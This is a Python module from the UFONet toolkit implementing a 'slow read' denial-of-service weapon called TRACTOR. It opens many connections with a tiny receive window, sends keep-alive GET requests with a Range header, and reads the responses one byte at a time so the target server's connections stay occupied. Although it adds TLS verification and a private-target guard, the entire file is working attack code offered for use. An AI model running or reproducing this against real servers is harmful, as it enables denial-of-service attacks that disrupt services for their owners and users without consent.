#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._http_attack import (
    AttackError,
    MAX_DURATION,
    AttackStats,
    SocketRegistry,
    bounded_float,
    close_socket,
    make_tls_context,
    parse_target,
    resolve_target,
)
import random
import socket
import time

# UFONet Slow Read (TRACTOR) - LORIS-style but reading the response 1 byte at a time
# holds the TCP window open by advertising a tiny receive window
#
# The historical count-based weapon.  It keeps its original
# "rounds = number of beams" semantics and its 30 second hold window, but the
# implementation was rewritten because the old one:
#   * never verified TLS (it forced CERT_NONE),
#   * kept its sockets in a list that was only closed on the exception path,
#   * had no private/special-target guard.

DEFAULT_HOLD = 30 # seconds the beams are held open


def tractorize(host, port, rounds, hold=DEFAULT_HOLD, strict_tls=True,
               socket_registry=None, stats=None, address=None, server_name=None):
    """Open `rounds` slow-read connections and hold them for a bounded time."""
    n = 0
    total = max(1, int(rounds))
    hold_seconds = bounded_float(hold, 'hold seconds', 1.0, float(MAX_DURATION))
    use_tls = (port == 443)
    ctx = None
    if use_tls:
        ctx = make_tls_context(strict_tls)
    name = str(server_name or host)
    socks = []
    try:
        for i in range(total):
            n += 1
            raw = None
            sock = None
            try:
                raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                raw.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 256)
                raw.settimeout(10)
                raw.connect((address or host, port))
                if socket_registry is not None:
                    socket_registry.register(raw)
                if use_tls:
                    sock = ctx.wrap_socket(raw, server_hostname=name)
                else:
                    sock = raw
                req = (
                    "GET /?_=" + str(random.randint(1, 10**9)) + " HTTP/1.1\r\n"
                    "Host: " + name + "\r\n"
                    "User-Agent: Mozilla/5.0 UFONet-TRACTOR\r\n"
                    "Accept: */*\r\n"
                    "Connection: keep-alive\r\n"
                    "Range: bytes=0-1\r\n"
                    "\r\n"
                )
                sock.sendall(req.encode('utf-8'))
                socks.append(sock)
                if stats is not None:
                    stats.increment("connections")
                print("[Info] [AI] [TRACTOR] 'tractor beam' ["+str(n)+"] -> [CONNECTED!]")
            except Exception as e:
                if sock is not None:
                    if socket_registry is not None:
                        socket_registry.unregister(sock)
                    close_socket(sock)
                elif raw is not None:
                    if socket_registry is not None:
                        socket_registry.unregister(raw)
                    close_socket(raw)
                print("[Error] [AI] [TRACTOR] Failed beam ["+str(n)+"]: " + type(e).__name__)
        deadline = time.time() + hold_seconds
        while time.time() < deadline and socks:
            for s in list(socks):
                try:
                    chunk = s.recv(1)
                    if not chunk:
                        socks.remove(s)
                        if socket_registry is not None:
                            socket_registry.unregister(s)
                        close_socket(s)
                except socket.timeout:
                    continue
                except Exception:
                    if s in socks:
                        socks.remove(s)
                    if socket_registry is not None:
                        socket_registry.unregister(s)
                    close_socket(s)
            time.sleep(2)
    finally:
        for s in socks:
            if socket_registry is not None:
                socket_registry.unregister(s)
            close_socket(s)


class SLOWREAD(object):
    def __init__(self, strict_tls=True, allow_private=False):
        self.strict_tls = bool(strict_tls)
        self.allow_private = bool(allow_private)

    def attacking(self, target, rounds):
        print("[Info] [AI] Slow Read (TRACTOR) is ready to fire: [" , rounds, "beams ]")
        try:
            parsed = parse_target(target)
            resolved = resolve_target(
                parsed,
                allow_private=getattr(self, 'allow_private', False),
            )
        except AttackError as exc:
            print("[Error] [AI] [TRACTOR] Invalid target -> [" + str(exc) + "]")
            return
        host = resolved.target.host
        port = resolved.target.port
        address = resolved.addresses[0][3]
        socket_registry = SocketRegistry()
        stats = AttackStats()
        tractorize(
            host,
            port,
            rounds,
            strict_tls=getattr(self, 'strict_tls', True),
            socket_registry=socket_registry,
            stats=stats,
            address=address,
            server_name=host,
        )
        socket_registry.close_all()
        print("[Info] [AI] [TRACTOR] Complete: connections=" + str(stats.get("connections")))
